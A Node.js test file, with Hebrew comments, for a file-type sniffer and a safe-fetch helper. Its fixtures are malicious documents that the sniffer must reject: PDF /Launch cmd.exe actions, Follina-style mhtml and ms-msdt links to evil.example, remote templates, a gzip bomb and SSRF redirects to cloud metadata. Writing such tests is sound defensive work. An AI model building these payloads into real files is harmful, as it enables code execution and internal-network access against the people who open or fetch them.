'use strict';
// 8.12.2026 – גיטי מורידה קובץ ושולחת לקבוצה, שלב 1: זיהוי סוג לפי תוכן (lib/sec-file-sniff.js) והאפשרויות החדשות של safe-fetch (types / max / accept / cd).
// בלי אמולטור ובלי רשת חיצונית: שרת דמה מקומי (listen(0)), safe-fetch במצב אמולטור (http רק ל-127.0.0.1).
const { describe, it, before, after } = require('node:test');
const assert = require('node:assert/strict');
const http = require('node:http');
const zlib = require('node:zlib');

process.env.FUNCTIONS_EMULATOR = 'true';
const FS = require('../functions/lib/sec-file-sniff');
const SF = require('../functions/lib/safe-fetch');

// zip מינימלי (deflate) – רק לבדיקות
function mkZip(files) {
  const loc = [], cen = [];
  let off = 0;
  for (const [name, content] of Object.entries(files)) {
    const nb = Buffer.from(name, 'utf8'), raw = Buffer.from(content), data = zlib.deflateRawSync(raw);
    const crc = typeof zlib.crc32 === 'function' ? zlib.crc32(raw) : 0;
    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(8, 8); lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(data.length, 18); lh.writeUInt32LE(raw.length, 22); lh.writeUInt16LE(nb.length, 26);
    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(8, 10); ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(data.length, 20); ch.writeUInt32LE(raw.length, 24); ch.writeUInt16LE(nb.length, 28); ch.writeUInt32LE(off, 42);
    loc.push(lh, nb, data); cen.push(ch, nb);
    off += 30 + nb.length + data.length;
  }
  const cd = Buffer.concat(cen), e = Buffer.alloc(22);
  e.writeUInt32LE(0x06054b50, 0); e.writeUInt16LE(cen.length / 2, 8); e.writeUInt16LE(cen.length / 2, 10); e.writeUInt32LE(cd.length, 12); e.writeUInt32LE(off, 16);
  return Buffer.concat([...loc, cd, e]);
}
const CT_DOCX = '<?xml version="1.0"?><Types><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>';
const CT_XLSX = '<?xml version="1.0"?><Types><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>';
const CT_DOCM = '<?xml version="1.0"?><Types><Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/></Types>';
const CT_XLSM = '<?xml version="1.0"?><Types><Override PartName="/xl/workbook.xml" ContentType="application/vnd.ms-excel.sheet.macroEnabled.main+xml"/></Types>';
const F = {
  pdf: Buffer.from('%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj\n%%EOF'),
  pdfLaunch: Buffer.from('%PDF-1.4\n1 0 obj << /S /Launch /F (cmd.exe) >> endobj\n%%EOF'),
  pdfLaunchHex: Buffer.from('%PDF-1.4\n1 0 obj << /S /L#61unch /F (cmd.exe) >> endobj\n%%EOF'),
  pdfEmb: Buffer.from('%PDF-1.4\n1 0 obj << /Names << /EmbeddedFiles 2 0 R >> >> endobj\n%%EOF'),
  png: Buffer.concat([Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]), Buffer.alloc(40)]),
  jpg: Buffer.concat([Buffer.from([0xff, 0xd8, 0xff, 0xe0]), Buffer.alloc(40)]),
  docx: mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', '_rels/.rels': '<?xml version="1.0"?><Relationships xmlns="x"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>' }),
  xlsx: mkZip({ '[Content_Types].xml': CT_XLSX, 'xl/workbook.xml': '<workbook/>' }),
  docm: mkZip({ '[Content_Types].xml': CT_DOCM, 'word/document.xml': '<w:document/>' }),
  xlsm: mkZip({ '[Content_Types].xml': CT_XLSM, 'xl/workbook.xml': '<workbook/>' }),
  docxVba: mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/vbaProject.bin': 'x' }),
  docxActiveX: mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/activeX/activeX1.xml': 'x' }),
  docxEmb: mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/embeddings/oleObject1.bin': 'x' }),
  docxTpl: mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/_rels/settings.xml.rels': '<Relationships><Relationship Type="attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>' }),
  zip: mkZip({ 'readme.txt': 'hello', 'a.exe': 'MZ' }),
  exe: Buffer.concat([Buffer.from('MZ'), Buffer.alloc(100)]),
  html: Buffer.from('<!doctype html><html><body>not a pdf</body></html>'),
  ole: Buffer.concat([Buffer.from([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]), Buffer.alloc(100)]),
};

describe('sniff – סוג לפי תוכן בלבד', () => {
  it('PDF (גם עם JavaScript) / PNG / JPEG / docx / xlsx תקינים – mime וסיומת נכונים', () => {
    assert.deepEqual(FS.sniff(F.pdf), { ok: true, ext: 'pdf', mime: 'application/pdf' });
    assert.deepEqual(FS.sniff(F.png), { ok: true, ext: 'png', mime: 'image/png' });
    assert.deepEqual(FS.sniff(F.jpg), { ok: true, ext: 'jpg', mime: 'image/jpeg' });
    assert.deepEqual(FS.sniff(F.docx), { ok: true, ext: 'docx', mime: FS.MIME.docx });
    assert.deepEqual(FS.sniff(F.xlsx), { ok: true, ext: 'xlsx', mime: FS.MIME.xlsx });
  });
  it('נדחים: docm / xlsm, docx עם vbaProject.bin / activeX / קובץ מוטמע / תבנית מרוחקת, zip רגיל', () => {
    assert.equal(FS.sniff(F.docm).why, 'macro');
    assert.equal(FS.sniff(F.xlsm).why, 'macro');
    assert.equal(FS.sniff(F.docxVba).why, 'macro');
    assert.equal(FS.sniff(F.docxActiveX).why, 'macro');
    assert.equal(FS.sniff(F.docxEmb).why, 'embedded');
    assert.equal(FS.sniff(F.docxTpl).why, 'remote-link');
    assert.equal(FS.sniff(F.zip).why, 'zip-other');
  });
  it('נדחים: exe (גם בשם form.pdf – השם לא משנה), HTML, doc/xls ישן, PDF עם /Launch (גם #61) או /EmbeddedFile, קובץ ריק / פגום', () => {
    assert.equal(FS.sniff(F.exe).why, 'type');
    assert.equal(FS.sniff(F.html).why, 'type');
    assert.equal(FS.sniff(F.ole).why, 'old-office');
    assert.equal(FS.sniff(F.pdfLaunch).why, 'pdf-launch');
    assert.equal(FS.sniff(F.pdfLaunchHex).why, 'pdf-launch');
    assert.equal(FS.sniff(F.pdfEmb).why, 'pdf-embedded');
    assert.equal(FS.sniff(Buffer.alloc(0)).why, 'type');
    assert.equal(FS.sniff('x').why, 'type');
    assert.equal(FS.sniff(Buffer.concat([Buffer.from([0x50, 0x4b, 0x03, 0x04]), Buffer.alloc(60)])).why, 'zip-bad');
    assert.equal(FS.sniff(F.docx.subarray(0, F.docx.length - 10)).why, 'zip-bad');
  });
});

describe('fileName – שם בטוח, סיומת לפי הזיהוי', () => {
  it('Content-Disposition (גם filename*=UTF-8), אחרת סוף הנתיב, אחרת "קובץ"', () => {
    assert.equal(FS.fileName("attachment; filename*=UTF-8''%D7%98%D7%95%D7%A4%D7%A1%20101.pdf", 'https://x.example/a', 'pdf'), 'טופס 101.pdf');
    assert.equal(FS.fileName('attachment; filename="form.exe"', 'https://x.example/a', 'pdf'), 'form.pdf');
    assert.equal(FS.fileName('', 'https://x.example/files/%D7%98%D7%95%D7%A4%D7%A1.docx?x=1', 'docx'), 'טופס.docx');
    assert.equal(FS.fileName('', 'https://x.example/', 'png'), 'קובץ.png');
  });
  it('בלי תווי בקרה / כיוון, / ו-\\ → _, עד 120 תווים', () => {
    const n = FS.fileName('attachment; filename="a‮b/c\\d\u0007.pdf"', '', 'pdf');
    assert.equal(n, 'ab_c_d.pdf');
    const L = FS.fileName('attachment; filename="' + 'א'.repeat(300) + '.pdf"', '', 'pdf');
    assert.ok(L.length <= 120 && L.endsWith('.pdf'));
    assert.equal(FS.fileName('attachment; filename=".."', '', 'pdf'), 'קובץ.pdf'); assert.equal(FS.fileName('attachment; filename=".htaccess"', '', 'png'), 'htaccess.png');
  });
});

describe('safe-fetch: אפשרויות חדשות (types / max / accept / cd); בלי אפשרויות – כמו קודם', () => {
  let srv, base, seen = {};
  const R = {};
  before(async () => {
    srv = http.createServer((req, res) => {
      seen.accept = req.headers.accept;
      const r = R[req.url];
      if (!r) { res.writeHead(404); return res.end(); }
      res.writeHead(r.status || 200, r.headers || {});
      res.end(r.body || '');
    });
    await new Promise((ok) => srv.listen(0, '127.0.0.1', ok));
    base = 'http://127.0.0.1:' + srv.address().port;
    const big = zlib.gzipSync(Buffer.alloc(11 * 1024 * 1024));
    Object.assign(R, {
      '/f.docx': { headers: { 'Content-Type': 'application/octet-stream', 'Content-Disposition': 'attachment; filename="f.docx"' }, body: F.docx },
      '/bomb': { headers: { 'Content-Type': 'application/pdf', 'Content-Encoding': 'gzip' }, body: big },
      '/cl': { headers: { 'Content-Type': 'application/pdf', 'Content-Length': String(11 * 1024 * 1024) }, body: '' },
      '/small': { headers: { 'Content-Type': 'application/pdf' }, body: Buffer.alloc(2000) },
      '/page': { headers: { 'Content-Type': 'text/html' }, body: '<p>x</p>' },
      '/toMeta': { status: 302, headers: { Location: 'https://169.254.169.254/latest/meta-data/' } },
      '/to10': { status: 302, headers: { Location: 'https://10.0.0.5/f.pdf' } },
      '/toLocal': { status: 302, headers: { Location: 'https://127.0.0.1/f.pdf' } },
      '/r1': { status: 302, headers: { Location: '/r2' } }, '/r2': { status: 302, headers: { Location: '/r3' } }, '/r3': { status: 302, headers: { Location: '/r4' } }, '/r4': { status: 302, headers: { Location: '/small' } },
    });
  });
  after(() => srv.close());
  const T = ['application/pdf', 'application/octet-stream'];
  it('בלי אפשרויות: octet-stream נדחה (type), ואין cd בתשובה – כמו קודם', async () => {
    await assert.rejects(SF.fetchSafe(base + '/f.docx'), { code: 'type' });
    const r = await SF.fetchSafe(base + '/small');
    assert.equal(r.type, 'application/pdf'); assert.ok(!('cd' in r));
    assert.match(seen.accept, /^text\/html,/);
  });
  it('עם types: octet-stream מתקבל, cd מוחזר, Accept שהועבר נשלח; דף HTML נדחה', async () => {
    const r = await SF.fetchSafe(base + '/f.docx', { types: T, max: 10 * 1024 * 1024, accept: 'application/pdf' });
    assert.equal(r.cd, 'attachment; filename="f.docx"'); assert.ok(r.buf.equals(F.docx)); assert.equal(seen.accept, 'application/pdf');
    await assert.rejects(SF.fetchSafe(base + '/page', { types: T }), { code: 'type' });
  });
  it('מעל 10MB נעצר (Content-Length, וגם פצצת gzip באמצע); max קטן נאכף', async () => {
    await assert.rejects(SF.fetchSafe(base + '/cl', { types: T, max: 10 * 1024 * 1024 }), { code: 'too-big' });
    await assert.rejects(SF.fetchSafe(base + '/bomb', { types: T, max: 10 * 1024 * 1024 }), { code: 'too-big' });
    await assert.rejects(SF.fetchSafe(base + '/small', { types: T, max: 1000 }), { code: 'too-big' });
  });
  it('הפניה ל-169.254.169.254 / 10.x / 127.0.0.1 (https) נחסמת; יותר מ-3 הפניות נחסמות', async () => {
    await assert.rejects(SF.fetchSafe(base + '/toMeta', { types: T }), { code: 'private' });
    await assert.rejects(SF.fetchSafe(base + '/to10', { types: T }), { code: 'private' });
    await assert.rejects(SF.fetchSafe(base + '/toLocal', { types: T }), { code: 'private' });
    await assert.rejects(SF.fetchSafe(base + '/r1', { types: T }), { code: 'redirects' });
  });
});

// ---------- סבב בדיקה 1: עקיפות שהבודק הוכיח (נכשלו לפני התיקון) ----------
// PDF עם זרמים: body = [[dict, data(Buffer)]]
function mkPdf(objs) {
  const parts = [Buffer.from('%PDF-1.7\n')];
  objs.forEach(([dict, data], i) => { parts.push(Buffer.from((i + 1) + ' 0 obj\n' + dict + '\nstream\n'), data, Buffer.from('\nendstream\nendobj\n')); });
  parts.push(Buffer.from('trailer << /Root 1 0 R >>\n%%EOF'));
  return Buffer.concat(parts);
}
const fl = (t) => zlib.deflateSync(Buffer.from(t));
describe('סבב 1 – ליקוי 1: PDF עם זרמים דחוסים', () => {
  it('/Launch בתוך זרם אובייקטים דחוס (ObjStm, FlateDecode) – נדחה; גם /La#75nch; גם /EF', () => {
    assert.equal(FS.sniff(mkPdf([['<< /Type /ObjStm /N 1 /First 4 /Filter /FlateDecode >>', fl('5 0 << /S /Launch /F (cmd.exe) >>')]])).why, 'pdf-launch');
    assert.equal(FS.sniff(mkPdf([['<< /Type /ObjStm /Filter /FlateDecode >>', fl('5 0 << /S /La#75nch /F (cmd.exe) >>')]])).why, 'pdf-launch');
    assert.equal(FS.sniff(mkPdf([['<< /Type /ObjStm /Filter [/FlateDecode] >>', fl('<< /Type /Filespec /F (a.exe) /EF << /F 9 0 R >> >>')]])).why, 'pdf-embedded');
    assert.equal(FS.sniff(mkPdf([['<< /Type /ObjStm /Filter /Fl#61teDecode >>', fl('<< /S /Launch >>')]])).why, 'pdf-launch');
  });
  it('זרם שלא נפרס / מסנן אחר / שרשרת מסננים / מוצפן / מעל התקרה – נדחה', () => {
    assert.equal(FS.sniff(mkPdf([['<< /Filter /FlateDecode >>', Buffer.from('not zlib data at all')]])).why, 'pdf-stream');
    assert.equal(FS.sniff(mkPdf([['<< /Filter /ASCII85Decode >>', Buffer.from('<~abc~>')]])).why, 'pdf-filter');
    assert.equal(FS.sniff(mkPdf([['<< /Filter [/ASCII85Decode /FlateDecode] >>', Buffer.from('x')]])).why, 'pdf-filter');
    assert.equal(FS.sniff(Buffer.concat([mkPdf([['<< /Filter 7 0 R >>', Buffer.from('x')]]), Buffer.from('\n7 0 obj /FlateDecode endobj')])).why, 'pdf-stream'); // סבב 2: מסנן עקיף – הזרם לא נפרס ו-FlateDecode בקובץ
    const enc = Buffer.concat([mkPdf([['<< /Length 3 >>', Buffer.from('abc')]]), Buffer.from('\ntrailer << /Encrypt 9 0 R >>')]);
    assert.equal(FS.sniff(enc).why, 'pdf-encrypted');
    assert.equal(FS.sniff(mkPdf([['<< /Filter /FlateDecode >>', zlib.deflateSync(Buffer.alloc(9 * 1024 * 1024))]])).why, 'pdf-big');
  });
  it('PDF רגיל עם זרם תוכן דחוס ותמונת JPEG – מתקבל (JavaScript מותר)', () => {
    const ok = mkPdf([['<< /Length 10 /Filter /FlateDecode >>', fl('BT /F1 12 Tf (Form 101) Tj ET')], ['<< /Subtype /Image /Filter /DCTDecode >>', Buffer.from([0xff, 0xd8, 0xff, 0x00, 0x73, 0x74])],
      ['<< /Type /ObjStm /Filter /FlateDecode >>', fl('<< /S /JavaScript /JS (AFNumber_Format(2)) >>')]]);
    assert.deepEqual(FS.sniff(ok), { ok: true, ext: 'pdf', mime: 'application/pdf' });
  });
});
describe('סבב 1 – ליקוי 2: קישורים ואובייקטים ב-Office', () => {
  const RELS = (t) => '<?xml version="1.0"?><Relationships xmlns="x">' + t + '</Relationships>';
  const OLE_T = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/oleObject';
  it('Follina: document.xml.rels עם oleObject חיצוני (mhtml:) – נדחה', () => {
    const z = mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/_rels/document.xml.rels': RELS('<Relationship Id="rId1" Type="' + OLE_T + '" Target="mhtml:https://evil.example/x.html!x-usc:https://evil.example/x.html" TargetMode="External"/>') });
    assert.notEqual(FS.sniff(z).ok, true); assert.ok(['embedded', 'remote-link'].includes(FS.sniff(z).why));
    const fr = mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/_rels/webSettings.xml.rels': RELS('<Relationship Id="r" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/frame" Target="https://evil.example/f" TargetMode="External"/>') });
    assert.equal(FS.sniff(fr).why, 'remote-link');
  });
  it('אובייקט OLE מחוץ ל-embeddings/ (word/media/oleObject1.bin) וקישור oleObject פנימי – נדחה', () => {
    assert.equal(FS.sniff(mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/media/oleObject1.bin': 'x' })).why, 'embedded');
    assert.equal(FS.sniff(mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/media/img9.bin': 'x', 'word/_rels/document.xml.rels': RELS('<Relationship Id="r" Type="' + OLE_T + '" Target="media/img9.bin"/>') })).why, 'embedded');
  });
  it('xlsx עם xl/externalLinks/ (DDE) – נדחה; קישור hyperlink חיצוני – מותר', () => {
    assert.equal(FS.sniff(mkZip({ '[Content_Types].xml': CT_XLSX, 'xl/workbook.xml': '<workbook/>', 'xl/externalLinks/externalLink1.xml': '<externalLink/>' })).why, 'remote-link');
    const ok = mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/_rels/document.xml.rels': RELS('<Relationship Id="r" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://gov.example/" TargetMode="External"/>') });
    assert.equal(FS.sniff(ok).ok, true);
  });
});

// ---------- סבב בדיקה 2: המעקפים מקובצי ההוכחה של הבודק (t.js, z.py) – נכשלו לפני התיקון ----------
describe('סבב 2 – PDF בלי תלות במילון', () => {
  const bad = zlib.deflateSync(Buffer.from('<< /S /Launch /F (cmd.exe) >>'));
  const pdf = (objs) => Buffer.concat([Buffer.from('%PDF-1.5\n'), ...objs, Buffer.from('\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n')]);
  const st = (dict, data) => Buffer.concat([Buffer.from('5 0 obj\n' + dict + '\nstream\n'), data, Buffer.from('\nendstream\nendobj\n')]);
  it('obj בתוך המילון אחרי /Filter, ריפוד מעל 4000 תווים, stream\\r לבד – /Launch נמצא', () => {
    assert.equal(FS.sniff(pdf([st('<< /Filter /FlateDecode /X (obj) /Length ' + bad.length + ' >>', bad)])).why, 'pdf-launch');
    assert.equal(FS.sniff(pdf([st('<< /Filter /FlateDecode /Pad (' + 'a'.repeat(4100) + ') /Length ' + bad.length + ' >>', bad)])).why, 'pdf-launch');
    assert.equal(FS.sniff(pdf([Buffer.concat([Buffer.from('5 0 obj\n<< /Filter /FlateDecode /Length ' + bad.length + ' >>\nstream\r'), bad, Buffer.from('\rendstream endobj')])])).why, 'pdf-launch');
  });
  it('endstream בתוך הנתונים הדחוסים (בלוק stored ואחריו בלוק דחוס) – /Launch נמצא', async () => {
    const dd = await new Promise((ok) => {
      const z = new zlib.Deflate({ level: 0 }), ch = [];
      z.on('data', (c) => ch.push(c)); z.on('end', () => ok(Buffer.concat(ch)));
      z.write(Buffer.from('x endstream x'));
      z.flush(zlib.constants.Z_SYNC_FLUSH, () => z.params(9, 0, () => { z.write(Buffer.from('<< /S /Launch /F (cmd) >>')); z.end(); }));
    });
    assert.ok(!dd.includes('Launch'));
    assert.equal(FS.sniff(pdf([st('<< /Filter /FlateDecode /Length ' + dd.length + ' >>', dd)])).why, 'pdf-launch');
  });
  it('adler שגוי (קורא סלחני פורס) – /Launch נמצא; מסנן #xx שאינו Flate / תמונה – נדחה; זרם JPEG בקובץ עם Flate – מתקבל', () => {
    const b2 = Buffer.from(bad); b2[b2.length - 1] ^= 0xff;
    assert.equal(FS.sniff(pdf([st('<< /Filter /FlateDecode >>', b2)])).why, 'pdf-launch');
    assert.equal(FS.sniff(pdf([st('<< /Filter /LZW#44ecode >>', Buffer.from('x'))])).why, 'pdf-filter');
    const ok = pdf([st('<< /Filter /FlateDecode >>', fl('BT (hi) Tj ET')), st('<< /Subtype /Image /Filter /DCTDecode >>', Buffer.from([0xff, 0xd8, 0xff, 0xe0, 1, 2, 3, 4, 5, 6]))]);
    assert.equal(FS.sniff(ok).ok, true);
  });
  it('PDF רגיל ו-PDF עם JS – עדיין מתקבלים', () => {
    assert.equal(FS.sniff(pdf([Buffer.from('1 0 obj\n<< /Type /Catalog >>\nendobj\n'), st('<< /Filter /FlateDecode >>', fl('BT (hi) Tj ET'))])).ok, true);
    assert.equal(FS.sniff(pdf([Buffer.from('1 0 obj\n<< /S /JavaScript /JS (app.alert(1)) >>\nendobj\n')])).ok, true);
  });
});
describe('סבב 2 – rels קשיח', () => {
  const H = 'http://schemas.openxmlformats.org/officeDocument/2006/relationships/';
  const dx = (rels) => mkZip({ '[Content_Types].xml': CT_DOCX, 'word/document.xml': '<w:document/>', 'word/_rels/document.xml.rels': rels });
  it('תג עם קידומת namespace (rel:Relationship) – נדחה', () => {
    assert.notEqual(FS.sniff(dx('<Relationships><rel:Relationship xmlns:rel="x" Id="a" Type="' + H + 'oleObject" Target="mhtml:https://e/x" TargetMode="External"/></Relationships>')).ok, true);
  });
  it('& בערך Type (oleObject&#x0A;) – נדחה; Target חיצוני עם mhtml: / file: / ms- – נדחה גם ב-hyperlink', () => {
    assert.notEqual(FS.sniff(dx('<Relationships><Relationship Id="a" Type="' + H + 'oleObject&#x0A;" Target="x" TargetMode="External"/></Relationships>')).ok, true);
    for (const t of ['mhtml:https://e/x!x-usc:https://e/x', 'file:///c:/x.exe', 'ms-msdt:/id x', 'search-ms:x']) assert.equal(FS.sniff(dx('<Relationships><Relationship Id="a" Type="' + H + 'hyperlink" Target="' + t + '" TargetMode="External"/></Relationships>')).why, 'remote-link', t);
  });
  it('הערה / DOCTYPE / UTF-16 / מאפיין כפול / TargetMode לא מוכר – נדחה', () => {
    assert.equal(FS.sniff(dx('<Relationships><!-- x --></Relationships>')).why, 'zip-bad');
    assert.equal(FS.sniff(dx('<!DOCTYPE x><Relationships/>')).why, 'zip-bad');
    assert.equal(FS.sniff(dx(Buffer.from('\ufeff<Relationships/>', 'utf16le'))).why, 'zip-bad');
    assert.equal(FS.sniff(dx('<Relationships><Relationship Id="a" Type="' + H + 'hyperlink" Type="' + H + 'oleObject" Target="https://a.example/"/></Relationships>')).why, 'zip-bad');
    assert.equal(FS.sniff(dx('<Relationships><Relationship Id="a" Type="' + H + 'hyperlink" Target="https://a.example/" TargetMode="external "/></Relationships>')).why, 'zip-bad');
  });
  it('docx עם hyperlink https (גם עם &amp; בכתובת) ו-xlsx רגיל – עדיין מתקבלים', () => {
    assert.equal(FS.sniff(dx('<?xml version="1.0" encoding="UTF-8" standalone="yes"?>\r\n<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="' + H + 'hyperlink" Target="https://gov.example/a?x=1&amp;y=2" TargetMode="External"/><Relationship Id="rId2" Type="' + H + 'styles" Target="styles.xml"/></Relationships>')).ok, true);
    assert.equal(FS.sniff(F.xlsx).ok, true);
  });
});
